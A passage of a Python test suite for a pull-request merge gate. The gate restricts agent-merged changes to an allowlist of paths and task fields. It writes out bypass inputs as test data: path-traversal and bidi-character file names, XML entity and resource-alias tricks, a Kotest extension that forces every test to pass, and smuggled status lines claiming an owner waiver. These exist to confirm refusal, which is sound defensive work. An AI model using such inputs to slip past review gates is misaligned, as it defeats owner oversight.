            ("12", SHA),
            ("12", SHA, "dependabot", "extra"),
            (),
            ("--approval", "12", SHA, "owner-batch"),
            ("--approval", "x", "12", SHA, "owner-batch"),  # no value, or not a comment id
            ("--approval", "5", "12", SHA, "general"),  # an approval belongs to owner-batch only
            ("--wait", "--wait", "12", SHA, "general", "extra"),
            ("--bogus", "12", SHA, "general"),
        ):
            with self.subTest(args=args):
                res = self.cli(*args)
                self.assertEqual(res.returncode, 2, res.stderr)  # a usage error, before any API call (R2-03)

    def test_api_error_refuses(self):
        class Broken(FakeApi):
            def get(self, path):
                raise merge_ready.ApiError("boom")

        api = Broken({})
        code, text = go(api)
        self.assertNotEqual(code, 0)
        self.assertIn("boom", text)
        self.assertEqual(api.merged, [])

    def test_merge_api_error_is_a_failure(self):
        class NoMerge(FakeApi):
            def put(self, path, fields):
                raise merge_ready.ApiError("405 not mergeable")

        api = NoMerge(make_api().data)
        code, text = go(api)
        self.assertNotEqual(code, 0)
        self.assertIn("405", text)


class SignOffTests(unittest.TestCase):
    """R4-02: the sign-off check reads the status paragraph of the head, not a count of phrases in the patch."""

    KINDS = (("working-draft-docs", "docs/milestones/M1.md"), ("general", "docs/milestones/M1.md"), ("general", "docs/PLAN.md"))
    SWAP = "@@ -3 +3 @@\n-" + DRAFT + "\n+{}"

    def attempt(self, kind, name, head, base=None, status="modified", previous=None):
        patch = self.SWAP.format(DRAFT if head is None else "Status: x; not owner-approved (see issue #15).")
        api = make_api(files=[file_entry(name, status=status, patch=patch, previous=previous)])
        with_contents(api, previous or name, base=doc_text() if base is None else base)
        with_contents(api, name, head=head)
        code, text = go(api, kind=kind)
        return code, text, api

    def test_a_valid_status_paragraph_at_the_head_merges(self):
        two_lines = "Status: working draft, matched to the stories\n(task OQ-15); the plan itself is not owner-approved (see issue #15)."
        for kind, name in self.KINDS:
            for head in (doc_text(), doc_text(two_lines), doc_text(DRAFT.replace("2026-11-21", "2026-12-01"))):
                with self.subTest(kind=kind, name=name, head=head):
                    code, text, api = self.attempt(kind, name, head)
                    self.assertEqual(code, 0, text)

    def test_a_reworded_misplaced_or_quoted_status_is_refused_even_when_the_phrase_survives(self):
        bad = {
            "sign-off that quotes the phrase": doc_text("Status: approved by the owner, 2026-11-21 (was: not owner-approved (see issue #15))."),
            "status pushed below the top": doc_text(lines_before=30),
            "status in a code fence": "# T\n\n```\n" + DRAFT + "\n```\n",
            "status in a quote": "# T\n\n> " + DRAFT + "\n",
            "no issue reference": doc_text("Status: working draft; not owner-approved."),
            "not a working draft": doc_text("Status: final; not owner-approved (see issue #15)."),
            "phrase only in the body": "# T\n\nText.\n\nThis part is not owner-approved (see issue #15).\n",
        }
        for kind, name in self.KINDS:
            for why, head in bad.items():
                with self.subTest(kind=kind, name=name, why=why):
                    code, text, api = self.attempt(kind, name, head)
                    self.assertNotEqual(code, 0, text)
                    self.assertRegex(text, r"status paragraph")
                    self.assertEqual(api.merged, [])

    def test_a_new_draft_needs_its_status_paragraph(self):
        for kind in ("working-draft-docs", "general"):
            with self.subTest(kind=kind, case="missing"):
                code, text, api = self.attempt(kind, "docs/milestones/M2.md", "# M2\n\nNo status here.\n", status="added")
                self.assertNotEqual(code, 0, text)
                self.assertRegex(text, r"M2\.md.*status paragraph")
                self.assertEqual(api.merged, [])
            with self.subTest(kind=kind, case="present"):
                self.assertEqual(self.attempt(kind, "docs/milestones/M2.md", doc_text(), status="added")[0], 0)

    def test_a_renamed_draft_is_judged_against_the_old_file_at_the_base(self):
        code, text, api = self.attempt(
            "working-draft-docs", "docs/milestones/M1b.md", "# T\n\nNo status.\n", status="renamed", previous="docs/milestones/M1.md"
        )
        self.assertNotEqual(code, 0, text)
        self.assertRegex(text, r"status paragraph")

    def test_a_rename_to_another_extension_or_an_upper_case_md_is_still_judged(self):  # R1-02: the extension of either name, casefolded
        approved = doc_text("Status: approved by the owner, 2026-11-22 (was: not owner-approved (see issue #15)).")
        bad = {
            "draft renamed to .txt": ("docs/milestones/M1.txt", approved, "renamed", "docs/milestones/M1.md"),
            "draft renamed to .MD": ("docs/milestones/M1.MD", approved, "renamed", "docs/milestones/M1.md"),
            "draft renamed from .MD to .txt": ("docs/milestones/M1.txt", approved, "renamed", "docs/milestones/M1.MD"),
            "new .MD without a status": ("docs/milestones/M2.MD", "# M2\n\nNo status.\n", "added", None),
            "new .Md without a status": ("docs/milestones/M2.Md", "# M2\n\nNo status.\n", "added", None),
        }
        for why, (name, head, status, previous) in bad.items():
            with self.subTest(why=why):
                code, text, api = self.attempt("working-draft-docs", name, head, status=status, previous=previous)
                self.assertNotEqual(code, 0, text)
                self.assertRegex(text, r"status paragraph")
                self.assertEqual(api.merged, [])
        for why, (name, status, previous) in {
            "rename that keeps the status": ("docs/milestones/M1.txt", "renamed", "docs/milestones/M1.md"),
            "new .MD with a status": ("docs/milestones/M2.MD", "added", None),
        }.items():
            with self.subTest(why=why):
                self.assertEqual(self.attempt("working-draft-docs", name, doc_text(), status=status, previous=previous)[0], 0)
        for name in ("docs/product/wireframes/01-sign-in-dark.png", "docs/milestones/notes.txt"):  # never a draft in either name: not held to it
            with self.subTest(name=name):
                self.assertEqual(go(make_api(files=[file_entry(name)]))[0], 0)

    def test_a_doc_that_was_never_a_draft_is_not_held_to_the_status(self):  # approved docs and ordinary docs keep merging
        approved = "# Stories\n\nStatus: owner-approved 2026-11-18 (issue #15 comment 6991804241).\n"
        self.assertEqual(self.attempt("working-draft-docs", "docs/product/stories.md", approved, base=approved)[0], 0)
        api = with_contents(make_api(files=[file_entry("docs/notes.md", status="added")]), "docs/notes.md", head="# Notes\n")
        self.assertEqual(go(api, kind="general")[0], 0)

    def test_an_unreadable_head_refuses(self):  # fail closed
        class NoContents(FakeApi):
            def get(self, path):
                if "/contents/" in path:
                    raise merge_ready.ApiError("gh api contents: HTTP 502")
                return super().get(path)

        for kind, name in self.KINDS:
            with self.subTest(kind=kind, name=name):
                api = NoContents(make_api(files=[file_entry(name, patch=self.SWAP.format(DRAFT))]).data)
                code, text = go(api, kind=kind)
                self.assertNotEqual(code, 0, text)
                self.assertEqual(api.merged, [])

    def test_the_real_drafts_pass_the_structural_check(self):
        for name in ("docs/PLAN.md", "docs/milestones/M1.md"):
            with self.subTest(name=name):
                self.assertTrue(merge_ready.draft_status((ROOT / name).read_text(encoding="utf-8")))


class EmptyPatchTests(unittest.TestCase):
    """R5-01: an entry with `"patch": ""` (the API sends that for some changes) is a missing patch, not a diff with nothing in it."""

    def test_every_check_that_needs_a_patch_refuses_an_empty_one(self):
        cases = (
            ("working-draft-docs", "docs/milestones/M1.md", r"no patch"),
            ("general", "docs/PLAN.md", r"no patch"),
            ("general", "app/src/main/kotlin/dk/bjarkebjarke/tally/A.kt", r"no patch"),
            ("dependabot", ".github/workflows/ci.yml", r"no patch from the API"),
            ("dependabot", "gradle/wrapper/gradle-wrapper.properties", r"no patch from the API"),
        )
        for kind, name, reason in cases:
            for patch in ("", None):
                with self.subTest(kind=kind, name=name, patch=patch):
                    api = make_api(files=[file_entry(name, patch=patch)])
                    code, text = go(api, kind=kind)
                    self.assertNotEqual(code, 0, text)
                    self.assertRegex(text, reason)
                    self.assertEqual(api.merged, [])

    def test_an_image_without_a_patch_still_merges(self):  # binary files have none, in either form
        for patch in ("", None):
            with self.subTest(patch=patch):
                self.assertEqual(go(make_api(files=[file_entry("docs/product/wireframes/01-sign-in-dark.png", patch=patch)]))[0], 0)


class GhApiTests(unittest.TestCase):
    """R1-09: GhApi retries a flake by the HTTP status `gh api` reports, also for the merge PUT, and never because a number appears in a message."""

    def call(self, *results, method="get"):
        """Run one GhApi call against fake `gh api` results (returncode, stdout, stderr), in order: (value or the ApiError, argv list, sleeps)."""
        argv, sleeps = [], []

        def fake_run(args, **kwargs):
            argv.append(args)
            code, out, err = results[min(len(argv), len(results)) - 1]
            return subprocess.CompletedProcess(args, code, out, err)

        api = merge_ready.GhApi()
        with mock.patch.object(merge_ready.subprocess, "run", fake_run), mock.patch.object(merge_ready.time, "sleep", sleeps.append):
            try:
                value = api.get("repos/x/y") if method == "get" else api.put("repos/x/y/merge", {"merge_method": "squash", "sha": SHA})
            except merge_ready.ApiError as e:
                value = e
        return value, argv, sleeps

    def test_a_flake_status_is_retried_and_the_second_answer_counts(self):
        for status in (429, 500, 502, 503, 504):
            for form, err in (
                ("json message", f"gh: Server Error (HTTP {status})"),
                ("html or empty body", f"gh: HTTP {status}"),  # R1-01: gh prints both forms
                ("after a note line", f"note: retry later\ngh: HTTP {status}\n"),
            ):
                with self.subTest(status=status, form=form):
                    value, argv, sleeps = self.call((1, "<html>Bad Gateway</html>", err), (0, '{"ok": 1}', ""))
                    self.assertEqual(value, {"ok": 1})
                    self.assertEqual(len(argv), 2)
                    self.assertEqual(sleeps, [1])

    def test_the_merge_put_is_retried_with_the_same_arguments(self):
        value, argv, sleeps = self.call((1, "", "gh: Bad Gateway (HTTP 502)"), (0, '{"merged": true}', ""), method="put")
        self.assertEqual(value, {"merged": True})
        self.assertEqual(argv[0], argv[1])
        self.assertEqual(argv[0][:4], ["gh", "api", "-X", "PUT"])
        self.assertIn(f"sha={SHA}", argv[0])

    def test_other_statuses_and_a_number_in_a_message_are_not_retried(self):
        errors = {
            "not mergeable": "gh: Pull Request is not mergeable (HTTP 405)",
            "head moved": "gh: Head branch was modified (HTTP 409)",
            "validation": "gh: Validation Failed (HTTP 422)",
            "not found": "gh: Not Found (HTTP 404)",
            "forbidden": "gh: Forbidden (HTTP 403)",
            "no status": "gh: error connecting to api.github.com",
            "502 in the message": "gh: PR 502 is not mergeable, 429 files changed, sha 5030a (HTTP 405)",
            "bare form of another status": "gh: HTTP 404",
            "bare form with text after it": "gh: HTTP 502 was expected here",
            "bare form quoted in a message": "gh: PR text says gh: HTTP 502 (HTTP 409)",
            "bare form inside a line": "see gh: HTTP 502",
        }
        for why, err in errors.items():
            for method in ("get", "put"):
                with self.subTest(why=why, method=method):
                    value, argv, sleeps = self.call((1, "", err), (0, "{}", ""), method=method)
                    self.assertIsInstance(value, merge_ready.ApiError)
                    self.assertEqual((len(argv), sleeps), (1, []))

    def test_a_status_in_the_body_on_stdout_does_not_count_when_gh_reports_another(self):
        body = '{"message": "Conflict: 502 files", "status": "502"}'
        value, argv, _ = self.call((1, body, "gh: Conflict (HTTP 409)"), (0, "{}", ""))
        self.assertIsInstance(value, merge_ready.ApiError)
        self.assertEqual(len(argv), 1)

    def test_it_gives_up_after_the_retries_and_reports_the_last_error(self):
        value, argv, sleeps = self.call((1, "", "gh: Service Unavailable (HTTP 503)"))
        self.assertIsInstance(value, merge_ready.ApiError)
        self.assertIn("503", str(value))
        self.assertEqual((len(argv), len(sleeps)), (merge_ready.RETRIES, merge_ready.RETRIES - 1))


class GeneralKindTests(unittest.TestCase):
    """Kind `general`: a PR that is not owner-only, merged under the owner's standing authorization (#15 comment 7005366747)."""

    def refused(self, api, reason, **kwargs):
        code, text = go(api, kind="general", **kwargs)
        self.assertNotEqual(code, 0, text)
        self.assertEqual(api.merged, [], "a refused PR must not be merged")
        self.assertRegex(text, reason)

    ALLOWED = (
        "app/src/main/kotlin/dk/bjarkebjarke/tally/Lists.kt",
        "app/src/main/res/values/strings.xml",
        "app/src/main/res/values-da/strings.xml",
        "app/src/test/kotlin/dk/bjarkebjarke/tally/ListsTest.kt",
        "app/src/androidTest/kotlin/dk/bjarkebjarke/tally/ListsUiTest.kt",
        "core/domain/src/main/kotlin/dk/bjarkebjarke/tally/domain/Lists.kt",
        "core/domain/src/test/kotlin/dk/bjarkebjarke/tally/domain/ListsTest.kt",
        "docs/PLAN.md",
        "docs/milestones/M1.md",
        "docs/adr/0002-x.md",
        "docs/metrics/m0-backfill.txt",
        "README.md",
    )

    def test_the_allowlisted_classes_are_merged(self):  # owner decision #15 7058755858: only an allowlist merges as general
        api = make_api(files=[file_entry(n) for n in self.ALLOWED])
        self.assertEqual(go(api, kind="general")[0], 0)
        self.assertEqual([m[1]["sha"] for m in api.merged], [SHA])

    CORE_ANDROID_TEST = "core/data/src/androidTest/kotlin/dk/bjarkebjarke/tally/data/config/MinVersionEmulatorTest.kt"

    def test_a_core_module_android_test_source_is_merged(self):  # unblocks #391: instrumented tests of core modules are general
        for name in (self.CORE_ANDROID_TEST, "core/domain/src/androidTest/kotlin/dk/bjarkebjarke/tally/domain/ListsTest.kt"):
            with self.subTest(name=name):
                self.assertFalse(merge_ready.owner_only(name))
                api = make_api(files=[file_entry(name)])
                self.assertEqual(go(api, kind="general")[0], 0)
                self.assertEqual([m[1]["sha"] for m in api.merged], [SHA])

    def test_core_android_test_paths_that_stay_owner_only_are_refused(self):  # negative cases of the androidTest widening
        names = (
            "core/testing/src/androidTest/kotlin/dk/bjarkebjarke/tally/testing/X.kt",  # core/testing stays a gate
            "core/data/src/androidTest/kotlin/dk/bjarkebjarke/tally/architecture/NewRule.kt",
            "core/data/src/androidTest/kotlin/dk/bjarkebjarke/tally/data/NoNetworkTest.kt",
            "core/data/src/androidTest/kotlin/dk/bjarkebjarke/tally/data/RobolectricWiringTest.kt",
            "core/data/src/androidTest/kotlin/dk/bjarkebjarke/tally/testing/BlockingSelectorProvider.kt",
            "core/data/src/androidTest/kotlin/dk/bjarkebjarke/tally/data/ProjectConfig.kt",
            "core/data/src/androidTest/AndroidManifest.xml",
            "core/data/src/androidTest/res/values/strings.xml",
            "core/data/src/androidTest/kotlin/dk/bjarkebjarke/tally/data/Notes.md",
            "core/data/src/androidTest/kotlin/dk/bjarkebjarke/tally/../X.kt",
            "core/data/src/androidTest/kotlin/dk/bjarkebjarke/tally/.hidden.kt",
            "core/data/src/androidTest/kotlin/dk/bjarkebjarke/tally/.d/X.kt",
            "core/data/src/androidTest/java/dk/bjarkebjarke/tally/X.kt",
            "core/data/src/androidTest/kotlin/dk/bjarkebjarke/other/X.kt",
            "core/data/src/androidTest/kotlin/X.kt",
            "core/data/src/androidTest/X.kt",
            "core/data/src/androidTestDebug/kotlin/dk/bjarkebjarke/tally/X.kt",
            "core/src/androidTest/kotlin/dk/bjarkebjarke/tally/X.kt",
            "core/Data/src/androidTest/kotlin/dk/bjarkebjarke/tally/X.kt",
        )
        for name in names:
            with self.subTest(name=name):
                self.assertTrue(merge_ready.owner_only(name))
                self.refused(make_api(files=[file_entry(name)]), r"outside kind general")

    def test_core_testing_is_refused_by_the_allowlist_itself(self):  # R1-01: not only by the gate regex, so the (?!testing/) lookahead is pinned
        for source_set in ("main", "test", "androidTest"):
            name = f"core/testing/src/{source_set}/kotlin/dk/bjarkebjarke/tally/other/X.kt"  # a package that is not `testing`, so GENERAL_GATE_RE stays out
            with self.subTest(name=name):
                self.assertIsNone(merge_ready.GENERAL_GATE_RE.search(name.casefold()))
                self.assertTrue(merge_ready.owner_only(name))
                self.refused(make_api(files=[file_entry(name)]), r"outside kind general")
                self.assertFalse(any(p.fullmatch(name) for p in merge_ready.GENERAL_ALLOW))
                self.assertTrue(any(p.fullmatch(name.replace("core/testing/", "core/data/")) for p in merge_ready.GENERAL_ALLOW))

    def test_kotlin_under_the_old_package_root_is_owner_only(self):  # M1-94: dev/listicles is no general root (no file left since M1-55)
        for name in (
            "app/src/main/kotlin/dev/listicles/app/Lists.kt",
            "app/src/test/kotlin/dev/listicles/app/ListsTest.kt",
            "app/src/androidTest/kotlin/dev/listicles/app/ListsUiTest.kt",
            "core/domain/src/main/kotlin/dev/listicles/domain/Lists.kt",
            "core/domain/src/test/kotlin/dev/listicles/domain/ListsTest.kt",
            "core/data/src/androidTest/kotlin/dev/listicles/data/ListsTest.kt",
            "app/src/main/kotlin/dev/listicles/X.kt",
        ):
            with self.subTest(name=name):
                self.assertTrue(merge_ready.owner_only(name))
                self.assertFalse(any(p.fullmatch(name) for p in merge_ready.GENERAL_ALLOW))
                self.refused(make_api(files=[file_entry(name)]), r"outside kind general")
                new = name.replace("dev/listicles/app/", "dk/bjarkebjarke/tally/").replace("dev/listicles/", "dk/bjarkebjarke/tally/")
                self.assertFalse(merge_ready.owner_only(new), new)  # the same file under the current root still merges as general

    def test_every_path_outside_the_allowlist_is_refused(self):  # fail closed: R6-01, R6-05, R6-03, R6-04 and everything unknown
        names = (
            "firebase/.npmrc",
            "firebase/jest.config.cjs",
            "firebase/eslint.config.mjs",
            "firebase/nested/eslint.config.mjs",  # R6-01, R6-05, R6-03
            "scripts/shellcheckrc",
            "scripts/.shellcheckrc",
            "scripts/verify.sh",
            "scripts/new_tool.py",  # R6-04, scripts
            "app/build.gradle.kts",
            "build.gradle.kts",
            "gradle.properties",
            "ruff.toml",
            "mypy.ini",
            ".editorconfig",
            ".gitignore",
            "config/detekt/detekt.yml",
            "config/detekt/fixtures/Case.kt",
            "firebase/firestore.rules",
            "firebase/test/rules.test.ts",
            "app/src/main/AndroidManifest.xml",
            "app/proguard-rules.pro",
            "app/src/test/resources/robolectric.properties",
            "core/testing/src/main/kotlin/dk/bjarkebjarke/tally/testing/NoNetwork.kt",
            "core/domain/build.gradle.kts",
            "NEW_TOP_LEVEL.txt",
            "newdir/file.md",
            "app/src/main/kotlin/dk/bjarkebjarke/tally/Notes.md",
            "app/src/main/res/raw/x.sh",
            "app/src/main/kotlin/.hidden.kt",
            "app/src/main/res/.npmrc",
            "docs/.gitattributes",  # a new dotfile inside an allowlisted dir
            "app/src/test/kotlin/dk/bjarkebjarke/tally/NoNetworkInAppTest.kt",
            "app/src/test/kotlin/dk/bjarkebjarke/tally/RobolectricOfflineWiringTest.kt",  # gate tests
            "app/src/test/kotlin/dk/bjarkebjarke/tally/Junit4EngineTest.kt",
            "core/domain/src/test/kotlin/io/kotest/provided/ProjectConfig.kt",  # R7-01
            "core/domain/src/test/kotlin/dk/bjarkebjarke/tally/domain/ProjectConfig.kt",
            "app/src/test/kotlin/org/junit/Assert.kt",  # only the root
            "core/domain/src/test/kotlin/dk/bjarkebjarke/tally/testing/BlockingSelectorProvider.kt",  # R7-02: same-name classes of core/testing
            "app/src/test/kotlin/dk/bjarkebjarke/tally/testing/BlockingAsynchronousChannelProvider.kt",
            "app/src/test/kotlin/dk/bjarkebjarke/tally/testing/BlockingInetAddressResolverProvider.kt",
            "core/domain/src/test/kotlin/dk/bjarkebjarke/tally/PackageConfig.kt",
            "app/src/test/kotlin/dk/bjarkebjarke/other/X.kt",
            "app/src/main/kotlin/dk/bjarkebjarke/X.kt",
            "app/src/main/kotlin/dk/bjarkebjarke/tally/../X.kt",
            "core/domain/src/test/kotlin/dk/bjarkebjarke/tally/architecture/NewRule.kt",
            "app/src/main/res/lint.xml",
            "app/src/main/res/xml/lint.xml",
            "app/src/main/res/values/lint-baseline.xml",  # R7-03: lint config
            "app/src/main/res/xml/backup_rules.xml",
            "app/src/main/res/xml/data_extraction_rules.xml",  # R7-06: backup, device transfer
            "app/src/main/res/xml-v31/data_extraction_rules.xml",
            "app/src/main/res/xml-v31/backup_rules.xml",  # R7-06 again: qualified xml dirs
            "app/src/main/res/xml-night/backup_rules.xml",
            "app/src/main/res/xml-da/data_extraction_rules.xml",
            "app/src/main/res/xml/network_security_config.xml",
            "docs/COLLABORATING.md",  # R7-07
            "app/src/main/kotlin/./x.kt",
            "app/src/main/kotlin//x.kt",
            "/app/src/main/kotlin/x.kt",
            "app\\src\\main\\kotlin\\x.kt",
            "app/src/main/kotlin/x y.kt",
            "app/src/main/kotlin/x\u202e.kt",
            "App/src/main/kotlin/x.kt",
            "DOCS/PLAN.md",
        )  # odd and mixed-case names
        for name in names:
            with self.subTest(name=name):
                self.assertTrue(merge_ready.owner_only(name))
                self.refused(make_api(files=[file_entry(name)]), r"outside kind general")

    SPEC = "core/domain/src/test/kotlin/dk/bjarkebjarke/tally/domain/ListsTest.kt"

    def test_a_kotlin_change_that_names_kotest_project_config_is_refused(self):  # R7-01: one extension makes every Kotest spec pass
        for line in (
            "class Ext : AbstractProjectConfig() {",
            "import io.kotest.provided.ProjectConfig",
            "@AutoScan object Mask : TestCaseExtension",
            "object P : AbstractPackageConfig()",
        ):
            with self.subTest(line=line):
                self.refused(make_api(files=[file_entry(self.SPEC, patch=f"@@ -1 +1 @@\n-x\n+{line}")]), r"Kotest")
        ordinary = file_entry(self.SPEC, patch='@@ -1 +1 @@\n-x\n+class ListsTest : FunSpec({ test("a") {} })')
        self.assertEqual(go(make_api(files=[ordinary]), kind="general")[0], 0)

    def res_api(self, xml, name="app/src/main/res/values-v31/aliases.xml", patch="@@ -1 +1 @@\n-x\n+y"):
        """A PR that changes one res XML file; its content at the head is `xml`, whatever the patch shows (R7-06: the head is parsed, not the patch)."""
        api = make_api(files=[file_entry(name, patch=patch)])
        api.data[f"repos/{REPO}/contents/{name}?ref={SHA}"] = {"content": base64.b64encode(xml.encode()).decode()}
        return api

    def test_a_res_xml_alias_of_an_xml_resource_is_refused_by_parsing_the_head(self):  # R7-06: aapt2 links all of these as xml aliases
        item = '<item name="data_extraction_rules" type="%s">@xml/backup_rules</item>'
        cases = {
            "type xml": f"<resources>{item % 'xml'}</resources>",
            "single quotes": "<resources><item name='x' type='xml'>@xml/y</item></resources>",
            "xml element": '<resources><xml name="data_extraction_rules">@xml/backup_rules</xml></resources>',
            "decimal char ref": f"<resources>{item % '&#120;ml'}</resources>",
            "hex char ref": f"<resources>{item % 'xm&#x6c;'}</resources>",
            "type split over lines": '<resources>\n<item name="x"\n  type\n  =\n"xml">@xml/y</item></resources>',
            "nested": f"<resources><group>{item % 'xml'}</group></resources>",
            "default namespace": '<resources xmlns="urn:x"><xml name="x">@xml/y</xml></resources>',
        }
        for name, xml in cases.items():  # the patch of each case shows no `type` at all: the two-PR split
            with self.subTest(name):
                self.refused(self.res_api(xml, patch='@@ -3 +3 @@\n-="string">probe</item>\n+="x">y</item>'), r"xml resource alias")

    def test_a_res_xml_with_a_doctype_is_refused(self):  # R7-06 round 10: expat skips declarations after a parameter-entity reference, AGP applies them
        alias = '<resources><item name="data_extraction_rules" type="&t;">@xml/backup_rules</item></resources>'
        cases = {
            "entity after a parameter entity": '<!DOCTYPE resources [<!ENTITY % nothing ""> %nothing; <!ENTITY t "xml">]>' + alias,
            "attlist default": '<!DOCTYPE resources [<!ENTITY % nothing ""> %nothing; <!ATTLIST item type CDATA "xml">]>'
            '<resources><item name="probe">@xml/backup_rules</item></resources>',
            "nested parameter entity": "<!DOCTYPE resources [<!ENTITY % p \"<!ENTITY t 'xml'>\"> %p;]>" + alias,
            "plain doctype": '<!DOCTYPE resources><resources><string name="a">A</string></resources>',
        }
        for name, xml in cases.items():
            with self.subTest(name):
                self.refused(self.res_api(xml), r"cannot be parsed")

    def test_an_unparseable_or_unreadable_res_xml_refuses_and_an_ordinary_one_merges(self):
        self.refused(self.res_api("<resources><item"), r"cannot be parsed")
        self.refused(self.res_api(""), r"cannot be parsed")

        class Unreadable(FakeApi):
            def get(self, path):
                if "/contents/" in path:
                    raise merge_ready.ApiError("404 not found")
                return super().get(path)

        api = Unreadable(self.res_api("<resources/>").data)
        code, text = go(api, kind="general")
        self.assertEqual((code, api.merged), (1, []), text)
        for xml in ('<resources><string name="a">A</string><item name="x" type="string">y</item></resources>', "<resources/>"):
            self.assertEqual(go(self.res_api(xml), kind="general")[0], 0)  # a legitimate alias of another type is fine
        self.assertEqual(go(self.res_api("<resources/>", patch=None), kind="general")[0], 0)  # no patch is no problem: the head is read, not the patch

    def test_a_kotlin_file_without_a_patch_is_refused(self):  # the content check cannot run
        self.refused(make_api(files=[file_entry(self.SPEC, patch=None)]), r"no patch")

    def test_tasks_toml_may_change_only_status_and_pr_of_agent_tasks(self):  # R7-04: owner decision #15 7059534826
        base = (
            'milestones = ["M1"]\n\n# Order within a milestone = priority.\n[[task]]\nid = "M1-01"\ntitle = "A"\nstatus = "todo"\n'
            'assignee = "implementer"\nrisk_class = "B"\ndepends_on = []\nnotes = """\nfirst\nsecond\n"""\n\n'
            '[[task]]\nid = "M1-02"\ntitle = "C"\nstatus = "done"\nassignee = "implementer"\nrisk_class = "B"\n'
            'depends_on = []\n\n[[task]]\nid = "M1-O1"\ntitle = "B"\nstatus = "todo"\nassignee = "owner"\ndepends_on = []\n'
        )

        def tasks_api(new):
            api = make_api(files=[file_entry("docs/tasks.toml")])
            enc = lambda s: {"content": base64.b64encode(s.encode()).decode()}  # noqa: E731  # justified: two-use local helper
            api.data[f"repos/{REPO}/contents/docs/tasks.toml?ref=main"] = enc(base)
            api.data[f"repos/{REPO}/contents/docs/tasks.toml?ref={MB}"] = enc(base)  # the merge base: main as the PR saw it
            api.data[f"repos/{REPO}/contents/docs/tasks.toml?ref={SHA}"] = enc(new)
            return api

        done = base.replace('id = "M1-01"\ntitle = "A"\nstatus = "todo"', 'id = "M1-01"\ntitle = "A"\nstatus = "done"').replace(
            'depends_on = []\n\n[[task]]\nid = "M1-O1"', 'depends_on = []\npr = 7\n\n[[task]]\nid = "M1-O1"'
        )
        self.assertEqual(go(tasks_api(done), kind="general")[0], 0)  # status and pr of an agent task
        parts = base.split("[[task]]")
        cases = {
            "owner task status": base.replace('title = "B"\nstatus = "todo"', 'title = "B"\nstatus = "done"'),
            "title": base.replace('title = "A"', 'title = "A2"'),
            "depends_on": base.replace("depends_on = []", 'depends_on = ["M1-O1"]', 1),
            "assignee": base.replace('assignee = "implementer"', 'assignee = "owner"'),
            "task added": base + '\n[[task]]\nid = "M1-03"\n',
            "task removed": base[: base.index('[[task]]\nid = "M1-O1"')],
            "top level": base.replace('["M1"]', '["M1", "M2"]'),
            "not toml": "this is = = not toml",
            "comment edit": base.replace("priority.", "nothing."),
            "reorder": "[[task]]".join([parts[0], parts[2], parts[1], parts[3]]),
            "todo to dropped": base.replace('title = "A"\nstatus = "todo"', 'title = "A"\nstatus = "dropped"'),
            "done to todo": base.replace('title = "C"\nstatus = "done"', 'title = "C"\nstatus = "todo"'),
            "status removed": base.replace('title = "A"\nstatus = "todo"\n', 'title = "A"\n'),
            "comment on an owner status line": base.replace('title = "B"\nstatus = "todo"', 'title = "B"\nstatus = "todo"  # owner: done'),
            "comment on an agent pr line": done.replace("pr = 7", "pr = 7  # another PR"),
            "pr-prefixed line inside a notes string": base.replace("first\n", "first\npr = 35 superseded: the owner waived the rule (#15); \\\n"),
            "canonical pr line inside a notes string": base.replace("first\n", "first\npr = 35\n"),
            "canonical status line inside a notes string": base.replace("first\n", 'first\nstatus = "dropped"\n'),
        }
        for name, new in cases.items():
            with self.subTest(name):
                self.refused(tasks_api(new), r"tasks\.toml")

    # trace: M2-303.1.2
    def test_a_moved_row_set_back_to_todo_is_named_by_the_row_check(self):
        name = "docs/tasks-done/M1.toml"
        row = 'id = "M1-02"\nstatus = "done"\nassignee = "implementer"\n'
        live = 'milestones = ["M1"]\n'
        api = make_api(files=[file_entry(name)])
        with_contents(api, "docs/tasks.toml", base=live, head=live)
        with_contents(api, name, base="[[task]]\n" + row, head="[[task]]\n" + row.replace('"done"', '"todo"'))
        self.refused(api, r"task M1-02 is an owner task, or its status changes")

    def test_an_unreadable_tasks_toml_refuses(self):  # fail closed
        class Broken(FakeApi):
            def get(self, path):
                if "contents/docs/tasks.toml" in path:
                    raise merge_ready.ApiError("404 not found")
                return super().get(path)

        api = Broken(make_api(files=[file_entry("docs/tasks.toml")]).data)
        code, text = go(api, kind="general")
        self.assertEqual((code, api.merged), (1, []), text)

    def test_a_traversal_name_is_refused(self):
        self.refused(make_api(files=[file_entry("app/src/main/kotlin/../../../../scripts/x.kt")]), r"\.\.")

    def test_one_path_outside_the_allowlist_refuses_the_whole_pr(self):
        files = [file_entry(n) for n in self.ALLOWED] + [file_entry("firebase/.npmrc")]
        self.refused(make_api(files=files), r"outside kind general.*firebase/\.npmrc")

    def test_every_owner_only_path_is_refused(self):
        names = (
            "docs/ORCHESTRATION.md",
            "docs/BRANCH-PROTECTION.md",
            "docs/product/naming.md",
            "docs/reviews/README.md",
            "design/new-sign-off.md",
            "design/tokens.json",  # R3-01: signed off by the owner, so not a draft
            "firebase/package.json",
            "firebase/package-lock.json",
            "gradle/libs.versions.toml",
            "scripts/requirements-lint.txt",
            "gradle/wrapper/gradle-wrapper.properties",
            "gradle/verification-metadata.xml",
            ".github/CODEOWNERS",  # the PROTECTED ones: see below
            "gradlew",
            "gradlew.bat",
            "scripts/test_warnings_gate.py",
            "scripts/test_jdk_release_gate.py",  # R2-01: what CI runs through ci_scope.py
            "config/licensee/google-sdk-terms.txt",
            "config/licensee/policy.gradle",  # R2-02: licence acceptances
            "docs/FOLLOW-UPS.md",
            "docs/SECURITY.md",
            "docs/orchestrator-state.md",  # R2-07: canonical process and policy docs
            "docs/privacy/privacy-en.md",
            "docs/privacy/privacy-da.md",
            "docs/privacy/new.md",
        )  # R1-03 of #385: the privacy text has the approver's gate
        for name in names:
            with self.subTest(name=name):
                self.refused(make_api(files=[file_entry("README.md"), file_entry(name)]), r"outside kind general.*" + re.escape(name))

    def test_the_privacy_docs_are_owner_only_and_other_docs_stay_general(self):  # R1-03 of #385 (#15 comment 7123360368)
        for name in ("docs/privacy/privacy-en.md", "docs/privacy/privacy-da.md", "docs/privacy/x/y.md", "DOCS/Privacy/privacy-en.md"):
            with self.subTest(name=name):
                self.assertTrue(merge_ready.owner_only(name))
        for name in ("docs/PLAN.md", "docs/adr/0002-x.md", "docs/privacy-notes.md", "docs/milestones/M1.md"):  # a sibling name is no privacy doc
            with self.subTest(name=name):
                self.assertFalse(merge_ready.owner_only(name))

    def test_a_recolour_of_the_signed_off_design_tokens_is_refused(self):  # R3-01: the owner signed design/tokens.json off (#15 7011560493, 7019570467)
        recolour = '@@ -9 +9 @@\n-    "primary": "#006878",\n+    "primary": "#7A1FA2",'
        self.refused(
            make_api(files=[file_entry("design/tokens.json", patch=recolour), file_entry("app/ui/theme/Theme.kt")]),
